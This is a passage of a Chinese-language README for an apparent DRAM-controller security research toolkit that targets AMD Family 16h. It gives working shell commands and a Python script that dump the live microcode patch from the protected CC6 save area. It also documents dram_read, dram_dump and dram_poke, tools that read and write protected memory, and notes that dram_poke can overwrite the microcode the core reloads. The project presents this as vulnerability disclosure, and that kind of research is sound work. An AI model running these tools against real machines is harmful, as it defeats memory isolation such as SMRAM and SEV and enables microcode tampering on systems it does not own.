./userspace/platform_check || exit 1
eval "$(sudo ./userspace/dram_carveouts --region cc6)"

# page 1 of core 0's save area is the live microcode patch body
sudo ./userspace/dram_dump --protected-pa $((CC6_BASE + 0x1800)) --length 0x5f0 \
    $(printf -- '--map %s ' data/maps/2x4gb_*.map) > ucode_ram.bin
```

把它与已知的补丁进行比对。

```shell
# did we find it?
python3 - <<'EOF'
ram = open("ucode_ram.bin", "rb").read()
chunks = [ram[i:i+16] for i in range(0, len(ram)-16, 16) if ram[i:i+16].count(0) <= 12]
for fam in (15, 16, 17, 19):
    uc = open(f"/lib/firmware/amd-ucode/microcode_amd_fam{fam}h.bin", "rb").read()
    print(f"fam{fam}h: {sum(c in uc for c in chunks):2}/{len(chunks)} chunks match")
EOF
```

看到这样的结果就是个好兆头。

```
fam15h:  0/94 chunks match
fam16h: 68/94 chunks match     <- the microcode the core is running
fam17h:  0/94 chunks match
fam19h:  0/94 chunks match
```

提取微码三元组。

```shell
od -Ax -tx1 -w20 ucode_ram.bin
```

```
000000 c1 df db eb 28 ac 06 00 f5 ff ff 00 e1 1d 0a f9 ff ef ff 2a
000014 e0 8f 2a c7 ff bf 07 00 ff ff bf 2a e0 1f e0 e7 78 df 7d c0
000028 ff ff cf bf 4c 20 06 00 cf 53 39 00 c0 df db eb fe ff ff 27
   [...]
000370 e1 1f c0 bf ff bf 07 00 ff 81 7f 00 e1 1f c0 bf ff 81 7f 00
*
0005f0
```

看，找到了。上面是各不相同的微操作（uop），下面是反复出现的 NOP 填充。

接下来就轮到 `dram_dump` 的配套工具 `dram_poke` 了。用来读取补丁的那个别名地址也能用来写入补丁，而核心退出空闲状态时重新加载的正是这份副本。

接下来做什么，就看你的想象力了。

* * *

## 构建

```
make        # builds kernel/spaghettify.ko and all userspace tools
make clean
```

* * *

## 用法

请以 root 身份运行。完整说明见 [USAGE.md](https://github.com/xoreaxeaxeax/skitter-creek-bath-salts/blob/main/USAGE.md)。

### `dram_read`

从受保护的内存地址执行一次简单的读取操作。

按 `--do-swizzle` / `--do-bankswap` 指定的方式翻转 DRAM 控制器中的相应位，进入加扰后的内存视图，从物理地址 `<pa>` 读取一个双字（dword），恢复 DCT 中各位的原值，再返回读到的值。

```
dram_read
    --pa <pa>
    --do-swizzle <0|1>
    --do-bankswap <0|1>
```

### `dram_poke`

向一段受保护的内存写入数据。

每个 `--map` 参数指定一份加扰映射，由 `unspaghettify.py --save-map` 根据 `gather_aliases.py` 收集的别名地址对求解得出。工具在启动时只计算一次 GF(2) 上的伪逆矩阵，再利用它从映射中反推出受保护范围内每个双字的别名地址。要扩大覆盖范围，可以传入多份映射，同一硬件上采集的每种 `(at_swizzle, at_bankswap)` 组合各对应一份。由于矩阵秩亏，不同加扰方式下无法覆盖的地址各不相同。对于给定的双字，工具会采用第一份能访问它的映射。

```
dram_poke
    [--dangerously-skip-calibration]
    [--calibrate-pa <hex>]
    [--strict-holes]
    [--no-verify]
    [--ignore-fw-mismatch]
    [--fenced-range <lo>,<hi>]
    [--allow-fenced-alias]
    -s, --protected-pa <pa>
    -l, --length <n>
    --map <file> [--map <file>]...
    < in.bin
```

### `dram_dump`

从一段受保护的内存中读取数据。

`--map` 的工作方式与 `dram_poke` 相同。每份加扰映射都由 `unspaghettify.py --save-map` 求解得出，只需计算一次 GF(2) 上的伪逆矩阵，就能反推出每个双字的别名地址。使用在不同 `(at_swizzle, at_bankswap)` 组合下采集的多份映射，可以让一份映射填补另一份映射因矩阵秩亏而留下的空洞，从而扩大覆盖范围。

```
dram_dump
    [--dangerously-skip-calibration]
    [--calibrate-pa <hex>]
    [--dry-run]
    [--ignore-fw-mismatch]
    [--fenced-range <lo>,<hi>]
    [--allow-fenced-alias]
    -s, --protected-pa <pa>
    -l, --length <n>
    --map <file> [--map <file>]...
```

整套工具链的文档涵盖了 `dram_state`、`dram_carveouts` 和 `dram_alias`，以及 `gather_aliases.py` / `unspaghettify.py` 分析流程，还给出了逐步讲解的端到端实例，并详述了内部工作原理。详见 **[USAGE.md](https://github.com/xoreaxeaxeax/skitter-creek-bath-salts/blob/main/USAGE.md)**。

* * *

## 各平台共有的流水线

`skitter-creek-bath-salts` 探究了 MCT/DCT 地址变换的最后几个阶段如何让建立在其上的所有安全机制失效。这里演示的漏洞利用只涉及 AMD Family 16h 上的一个配置寄存器。之所以选它，是因为数据手册提供的信息足够我们入手。而它所破坏的那条 _流水线_ 却无处不在。

通道交错、Rank 交错、Bank 交错、地址位重排、片选归一化——每个现代内存控制器都以某种方式实现了这一整套操作。AMD。Intel。ARM。RISC-V。移动设备。服务器。嵌入式系统。它们的底层架构如出一辙。

位于这一切 _之上_ 的，有 SEV、SGX、TDX、TrustZone、CCA Realms、pKVM、CoVE、SEP、PSP、ME、T-SEG、SMRAM 和 C6 状态保存区。DRAM 里的一切，哪怕被严密隔离，连 ring-0 乃至 CPU 自己都看不见，也都依赖于 `*p` 流水线的最后几层。而我们对这条流水线的探索才刚刚开始。

* * *

## 参考资料

-   Black Hat 2026 — 把 DRAM 搅成一团意面（即将发布）

* * *

## 作者

`skitter-creek-bath-salts` 是 Christopher Domas（[@xoreaxeaxeax](https://x.com/xoreaxeaxeax/)）的研究项目

* * *

![实验](articles/a24/images/a24-004.jpg)

* * *
